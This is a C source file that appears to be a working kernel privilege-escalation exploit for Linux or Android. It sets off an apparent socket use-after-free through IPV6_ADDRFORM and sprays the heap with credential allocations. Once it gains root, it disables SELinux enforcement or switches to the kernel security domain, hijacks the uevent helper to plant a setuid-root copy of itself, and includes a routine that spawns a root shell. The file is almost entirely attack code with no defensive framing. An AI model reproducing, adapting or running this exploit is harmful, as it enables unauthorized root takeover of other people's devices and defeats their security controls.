#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ipc.h>
#include <sys/mman.h>
#include <sys/msg.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "ic_uar466_target.h"

#ifndef SYS_setfsuid
#define SYS_setfsuid 151
#endif

#define CC_TRIGGER_COUNT 5200
#define CC_FLUSH_COUNT 420
#define CC_TRIGGER_INTERVAL_US 1500
#define CC_HOLE_RCU_WAIT_MS 60
#define CC_POST_RESERVE_WAIT_MS 40
#define CC_LATE_PRESSURE_MIB 220
#define CC_ORDER0_CHARGE_MIB 128
#define CC_CHILD_STACK (32U * 1024U)
#define CC_ROOT_HELPER_MODE 04711
#define CC_MAX_ATTEMPTS 6
#define CC_VICTIM_WAVE 1

struct cc_profile {
	int victims;
	int hole_multiplier;
	int headroom_mib;
};

static const struct cc_profile cc_attempts[CC_MAX_ATTEMPTS] = {
	{ 6800, 4, 700 },
	{ 9000, 3, 750 },
	{ 3400, 8, 700 },
	{ 6800, 4, 700 },
	{ 9000, 3, 750 },
	{ 3400, 8, 700 },
};

struct cc_shared {
	atomic_int victims_pinned;
	atomic_int victims_ready;
	atomic_int credential_round_phase;
	atomic_int credential_allocations_completed;
	atomic_int probe_gate;
	atomic_int chain_done;
	atomic_int chain_errno;
	atomic_int root_read_ok;
	atomic_int winner_pid;
	atomic_int stop;
	atomic_int id_zero_rounds;
};

static struct cc_shared g_shared;
static int g_control_read = -1;
static int g_control_write = -1;
static char g_self_path[PATH_MAX];
static char g_root_helper_path[PATH_MAX];

static uint64_t cc_now_ns(void)
{
	struct timespec ts;

	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}

static void cc_sleep_us(long us)
{
	struct timespec ts = { .tv_sec = us / 1000000L,
			       .tv_nsec = (us % 1000000L) * 1000L };

	nanosleep(&ts, NULL);
}

static int cc_pin_cpu(int cpu)
{
	cpu_set_t set;

	CPU_ZERO(&set);
	CPU_SET(cpu % CC_TARGET_CPUS, &set);
	return sched_setaffinity(0, sizeof(set), &set);
}

static void *cc_pressure_alloc(size_t bytes)
{
	char *map = mmap(NULL, bytes, PROT_READ | PROT_WRITE,
			 MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);

	if (map == MAP_FAILED)
		return NULL;
	madvise(map, bytes, MADV_NOHUGEPAGE);
	memset(map, 0x41, bytes);
	return map;
}

static int cc_make_trigger(uint16_t port, int *parent_fd, int *child2_fd)
{
	struct sockaddr_in6 addr6;
	struct sockaddr_in addr4;
	struct sockaddr unspec = { .sa_family = AF_UNSPEC };
	socklen_t len = sizeof(addr4);
	int one = 1;
	int zero = 0;
	int family = AF_INET;
	int lfd = -1, cfd = -1, sfd = -1, wfd = -1, s2fd = -1;
	uint16_t child_port;

	lfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (lfd < 0)
		return -1;
	setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	setsockopt(lfd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero));
	memset(&addr6, 0, sizeof(addr6));
	addr6.sin6_family = AF_INET6;
	addr6.sin6_addr = in6addr_loopback;
	addr6.sin6_port = htons(port);
	if (bind(lfd, (struct sockaddr *)&addr6, sizeof(addr6)) ||
	    listen(lfd, 4))
		goto fail;
	cfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (cfd < 0 || connect(cfd, (struct sockaddr *)&addr6, sizeof(addr6)))
		goto fail;
	sfd = accept(lfd, NULL, NULL);
	if (sfd < 0)
		goto fail;
	if (setsockopt(sfd, IPPROTO_IPV6, IPV6_ADDRFORM, &family,
		       sizeof(family)))
		goto fail;
	if (connect(sfd, &unspec, sizeof(unspec)) && errno != EAFNOSUPPORT &&
	    errno != EINVAL)
		goto fail;
	setsockopt(sfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	child_port = 0;
	if (getsockname(sfd, (struct sockaddr *)&addr4, &len) == 0)
		child_port = ntohs(addr4.sin_port);
	memset(&addr4, 0, sizeof(addr4));
	addr4.sin_family = AF_INET;
	addr4.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	addr4.sin_port = htons(child_port);
	if (bind(sfd, (struct sockaddr *)&addr4, sizeof(addr4)) ||
	    listen(sfd, 4))
		goto fail;
	wfd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (wfd < 0 || connect(wfd, (struct sockaddr *)&addr4, sizeof(addr4)))
		goto fail;
	s2fd = accept(sfd, NULL, NULL);
	if (s2fd < 0)
		goto fail;
	close(wfd);
	close(cfd);
	*parent_fd = sfd;
	*child2_fd = s2fd;
	return 0;
fail:
	if (wfd >= 0)
		close(wfd);
	if (s2fd >= 0)
		close(s2fd);
	if (sfd >= 0)
		close(sfd);
	if (cfd >= 0)
		close(cfd);
	if (lfd >= 0)
		close(lfd);
	return -1;
}

struct cc_victim_arg {
	int index;
	atomic_int ready;
	atomic_int release_first;
	atomic_int stop;
};

static int cc_cred_alloc(void)
{
	uid_t uid = getuid();
	gid_t gid = getgid();

	if (setresuid(uid, uid, uid))
		return errno;
	if (setresgid(gid, gid, gid))
		return errno;
	return 0;
}

static int cc_read_root_file(void)
{
	char buffer[64];
	int fd = open(CC_ROOT_ONLY_PATH, O_RDONLY | O_CLOEXEC);
	ssize_t got;

	if (fd < 0)
		return -1;
	got = read(fd, buffer, sizeof(buffer));
	close(fd);
	return got > 0 ? 0 : -1;
}

static int cc_cred_hit(void)
{
	uid_t ruid, euid, suid;
	gid_t rgid, egid, sgid;

	if (getresuid(&ruid, &euid, &suid) || getresgid(&rgid, &egid, &sgid))
		return 0;
	if ((uid_t)syscall(SYS_setfsuid, (uid_t)-1) == 0)
		return 1;
	if ((gid_t)syscall(SYS_setfsgid, (gid_t)-1) == 0)
		return 1;
	return ruid == 0 || euid == 0 || suid == 0;
}

static int cc_selinux_enforcing(void)
{
	char buffer[8];
	int fd = open(CC_SELINUX_ENFORCE_PATH, O_RDONLY | O_CLOEXEC);
	ssize_t got;

	if (fd < 0)
		return 0;
	got = read(fd, buffer, sizeof(buffer));
	close(fd);
	return got > 0 && buffer[0] == '1';
}

static int cc_selinux_relax(void)
{
	int fd = open(CC_SELINUX_ENFORCE_PATH, O_WRONLY | O_CLOEXEC);

	if (fd < 0)
		return -errno;
	if (write(fd, "0", 1) != 1) {
		close(fd);
		return -errno;
	}
	close(fd);
	return 0;
}

static int cc_selinux_set_domain(void)
{
	int fd = open(CC_SELINUX_ATTR_PATH, O_WRONLY | O_CLOEXEC);

	if (fd < 0)
		return -errno;
	if (write(fd, "u:r:kernel:s0", 13) != 13) {
		close(fd);
		return -errno;
	}
	close(fd);
	return 0;
}

static int cc_selinux_read_domain(char *out, size_t size)
{
	int fd = open(CC_SELINUX_ATTR_PATH, O_RDONLY | O_CLOEXEC);
	ssize_t got;

	if (fd < 0)
		return -errno;
	got = read(fd, out, size - 1);
	close(fd);
	if (got <= 0)
		return -EIO;
	out[got] = 0;
	return 0;
}

static int cc_selinux_post(void)
{
	char dom[128];
	int relaxed = 0;

	if (!cc_selinux_enforcing())
		return 0;
	if (cc_selinux_relax() == 0)
		relaxed = 1;
	if (!relaxed && cc_selinux_set_domain() == 0)
		relaxed = 1;
	(void)cc_selinux_read_domain(dom, sizeof(dom));
	return relaxed;
}

static void cc_run_uevent_chain(void)
{
	char helper[PATH_MAX];
	int fd;
	ssize_t length = readlink("/proc/self/exe", g_self_path,
				  sizeof(g_self_path) - 1);

	if (length <= 0)
		return;
	g_self_path[length] = 0;
	if (snprintf(helper, sizeof(helper), "|%s uevent",
		     g_self_path) >= (int)sizeof(helper))
		return;
	fd = open(CC_UEVENT_HELPER, O_WRONLY | O_CLOEXEC);
	if (fd < 0)
		return;
	if (write(fd, helper, strlen(helper) + 1) !=
	    (ssize_t)(strlen(helper) + 1)) {
		close(fd);
		return;
	}
	close(fd);
	fd = open(CC_UEVENT_TRIGGER, O_WRONLY | O_CLOEXEC);
	if (fd < 0)
		return;
	(void)write(fd, "add", 3);
	close(fd);
}

static void *cc_victim_main(void *opaque)
{
	struct cc_victim_arg *arg = opaque;
	int phase;

	cc_pin_cpu(arg->index % CC_TARGET_CPUS);
	(void)cc_cred_alloc();
	atomic_store(&arg->ready, 1);
	atomic_store(&g_shared.victims_pinned,
		     atomic_load(&g_shared.victims_pinned) + 1);
	while (!atomic_load(&arg->release_first))
		cc_sleep_us(200);
	atomic_store(&g_shared.victims_ready,
		     atomic_load(&g_shared.victims_ready) + 1);
	for (;;) {
		phase = atomic_load(&g_shared.credential_round_phase);
		if (phase == 1)
			break;
		if (atomic_load(&arg->stop))
			_exit(0);
		cc_sleep_us(500);
	}
	(void)cc_cred_alloc();
	atomic_store(&g_shared.credential_allocations_completed,
		     atomic_load(&g_shared.credential_allocations_completed) + 1);
	while (!atomic_load(&g_shared.probe_gate))
		cc_sleep_us(500);
	for (;;) {
		if (atomic_load(&g_shared.stop))
			_exit(0);
		if (cc_cred_hit()) {
			atomic_store(&g_shared.root_read_ok,
				     cc_read_root_file() == 0);
			atomic_store(&g_shared.winner_pid, (int)getpid());
			atomic_store(&g_shared.id_zero_rounds,
				     atomic_load(&g_shared.id_zero_rounds) + 1);
			if (!cc_selinux_enforcing()) {
				atomic_store(&g_shared.chain_done, 1);
			} else if (cc_selinux_post() == 0) {
				cc_run_uevent_chain();
				atomic_store(&g_shared.chain_done, 1);
			} else {
				atomic_store(&g_shared.chain_errno, 1);
			}
			for (;;)
				pause();
		}
		cc_sleep_us(2000);
	}
	return NULL;
}

struct cc_closer_arg {
	int child_fd;
};

static void *cc_closer_main(void *opaque)
{
	struct cc_closer_arg *arg = opaque;
	char token;

	if (read(g_control_read, &token, 1) != 1)
		return NULL;
	close(arg->child_fd);
	return NULL;
}

static int cc_map_reserve(int count, int **out)
{
	int *fds = calloc((size_t)count, sizeof(*fds));
	int i;

	if (!fds)
		return -ENOMEM;
	for (i = 0; i < count; i++) {
		struct sockaddr_in6 addr;
		int fd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);

		fds[i] = -1;
		if (fd < 0)
			break;
		memset(&addr, 0, sizeof(addr));
		addr.sin6_family = AF_INET6;
		addr.sin6_addr = in6addr_loopback;
		if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) ||
		    listen(fd, 1)) {
			close(fd);
			break;
		}
		fds[i] = fd;
	}
	*out = fds;
	return i;
}

static void cc_release_reserve(int *fds, int from, int to)
{
	int i;

	for (i = from; i < to; i++) {
		if (fds[i] >= 0) {
			close(fds[i]);
			fds[i] = -1;
		}
	}
}

static int cc_groom_cred_holes(int victims, int multiplier)
{
	int i;

	for (i = 0; i < victims * multiplier; i++) {
		pid_t pid = fork();

		if (pid == 0) {
			(void)cc_cred_alloc();
			_exit(0);
		}
		if (pid > 0)
			(void)waitpid(pid, NULL, 0);
	}
	return 0;
}

static int cc_wait_chain(void)
{
	int loops = 750;

	while (loops-- > 0) {
		struct stat info;

		if (stat(g_root_helper_path, &info) == 0 && info.st_uid == 0 &&
		    (info.st_mode & 07777) == CC_ROOT_HELPER_MODE)
			return 0;
		if (atomic_load(&g_shared.chain_done))
			return 0;
		cc_sleep_us(20000);
	}
	return -1;
}

static void cc_become_root_shell(void)
{
	char *args[] = { (char *)"sh", (char *)"-i", NULL };
	char *env[] = { (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
			(char *)"HOME=/", NULL };

	(void)cc_selinux_post();
	(void)setresgid(0, 0, 0);
	(void)setresuid(0, 0, 0);
	execve(CC_SHELL_PATH, args, env);
	execve("/system/bin/sh", args, env);
	_exit(127);
}

static int cc_run_attempt(const struct cc_profile *profile)
{
	struct cc_victim_arg *victims = NULL;
	pthread_t *victim_threads = NULL;
	pthread_t *closers = NULL;
	struct cc_closer_arg *closer_args = NULL;
	int *parent_fds = NULL;
	int *child2_fds = NULL;
	int *reserve = NULL;
	void *pressure = NULL;
	size_t pressure_bytes;
	int created = 0;
	int made = 0;
	int i, reserve_count;
	int ret = -1;

	pressure_bytes = (size_t)CC_LATE_PRESSURE_MIB * 1024U * 1024U;
	victims = calloc((size_t)profile->victims, sizeof(*victims));
	victim_threads = calloc((size_t)profile->victims, sizeof(*victim_threads));
	closers = calloc(CC_TRIGGER_COUNT, sizeof(*closers));
	closer_args = calloc(CC_TRIGGER_COUNT, sizeof(*closer_args));
	parent_fds = calloc(CC_TRIGGER_COUNT, sizeof(int));
	child2_fds = calloc(CC_TRIGGER_COUNT, sizeof(int));
	if (!victims || !victim_threads || !closers || !closer_args ||
	    !parent_fds || !child2_fds)
		goto out;
	for (i = 0; i < CC_TRIGGER_COUNT; i++) {
		parent_fds[i] = -1;
		child2_fds[i] = -1;
	}

	pressure = cc_pressure_alloc(pressure_bytes);
	reserve_count = cc_map_reserve(CC_FLUSH_COUNT, &reserve);

	for (i = 0; i < profile->victims; i++) {
		victims[i].index = i;
		atomic_init(&victims[i].ready, 0);
		atomic_init(&victims[i].release_first, 0);
		atomic_init(&victims[i].stop, 0);
		if (pthread_create(&victim_threads[i], NULL, cc_victim_main,
				   &victims[i]))
			break;
		created++;
	}
	if (!created)
		goto out;
	for (i = 0; i < created; i++)
		while (!atomic_load(&victims[i].ready))
			cc_sleep_us(200);
	for (i = 0; i < created; i++)
		atomic_store(&victims[i].release_first, 1);
	cc_sleep_us(100000);

	for (i = 0; i < CC_TRIGGER_COUNT; i++) {
		if (cc_make_trigger((uint16_t)(CC_BASE_PORT + i),
				    &parent_fds[i], &child2_fds[i]))
			break;
		made++;
	}
	if (made < 16)
		goto out;
	for (i = 0; i < made; i++) {
		if (parent_fds[i] >= 0) {
			close(parent_fds[i]);
			parent_fds[i] = -1;
		}
	}
	cc_sleep_us(2000000);
	cc_release_reserve(reserve, 0, reserve_count);
	free(reserve);
	reserve = NULL;
	cc_sleep_us((long)CC_POST_RESERVE_WAIT_MS * 1000L);
	if (pressure) {
		munmap(pressure, pressure_bytes);
		pressure = NULL;
	}
	(void)cc_groom_cred_holes(created, profile->hole_multiplier);
	cc_sleep_us((long)CC_HOLE_RCU_WAIT_MS * 1000L);
	atomic_store(&g_shared.credential_round_phase, 1);
	cc_sleep_us(150000);
	atomic_store(&g_shared.probe_gate, 1);
	cc_sleep_us(300000);

	for (i = 0; i < made; i++) {
		if (child2_fds[i] < 0)
			continue;
		closer_args[i].child_fd = child2_fds[i];
		if (pthread_create(&closers[i], NULL, cc_closer_main,
				   &closer_args[i]))
			continue;
	}
	for (i = 0; i < made; i++) {
		char token = 'X';

		if (write(g_control_write, &token, 1) != 1)
			break;
		cc_sleep_us(CC_TRIGGER_INTERVAL_US);
		if (atomic_load(&g_shared.winner_pid))
			break;
	}
	for (i = 0; i < 250; i++) {
		if (atomic_load(&g_shared.winner_pid))
			break;
		cc_sleep_us(20000);
	}
	ret = atomic_load(&g_shared.winner_pid) ? 0 : -1;
out:
	if (reserve) {
		cc_release_reserve(reserve, 0, reserve_count);
		free(reserve);
	}
	if (pressure)
		munmap(pressure, pressure_bytes);
	for (i = 0; i < CC_TRIGGER_COUNT; i++) {
		if (parent_fds[i] >= 0)
			close(parent_fds[i]);
		if (child2_fds[i] >= 0)
			close(child2_fds[i]);
	}
	for (i = 0; i < created; i++)
		atomic_store(&victims[i].stop, 1);
	free(victims);
	free(victim_threads);
	free(closers);
	free(closer_args);
	free(parent_fds);
	free(child2_fds);
	return ret;
}

static int uar466_stage(int argc, char **argv)
{
	int attempt;

	setvbuf(stdout, NULL, _IONBF, 0);
	if (argc > 1 && strcmp(argv[1], "uevent") == 0) {
		int in = open("/proc/self/exe", O_RDONLY | O_CLOEXEC);
		int out;
		char buffer[32768];
		ssize_t got;

		if (in < 0)
			_exit(1);
		got = read(in, buffer, sizeof(buffer));
		close(in);
		if (got <= 0)
			_exit(1);
		out = open(CC_ROOT_HELPER_PATH, O_WRONLY | O_CREAT | O_TRUNC |
			   O_CLOEXEC, 0700);
		if (out < 0)
			_exit(1);
		if (write(out, buffer, (size_t)got) != got)
			_exit(1);
		close(out);
		(void)chmod(CC_ROOT_HELPER_PATH, CC_ROOT_HELPER_MODE);
		(void)chown(CC_ROOT_HELPER_PATH, 0, 0);
		_exit(0);
	}

	if (0)
		cc_become_root_shell();
	if (readlink("/proc/self/exe", g_self_path,
		     sizeof(g_self_path) - 1) <= 0)
		return 1;
	if (snprintf(g_root_helper_path, sizeof(g_root_helper_path), "%s.%d",
		     CC_ROOT_HELPER_PATH, (int)getpid()) >=
	    (int)sizeof(g_root_helper_path))
		return 1;
	{
		int fds[2];

		if (pipe(fds))
			return 1;
		g_control_read = fds[0];
		g_control_write = fds[1];
	}
	for (attempt = 0; attempt < CC_MAX_ATTEMPTS; attempt++) {
		if (cc_run_attempt(&cc_attempts[attempt]) == 0)
			break;
	}
	if (!atomic_load(&g_shared.winner_pid))
		return 2;
	(void)cc_wait_chain();
	return 0;
}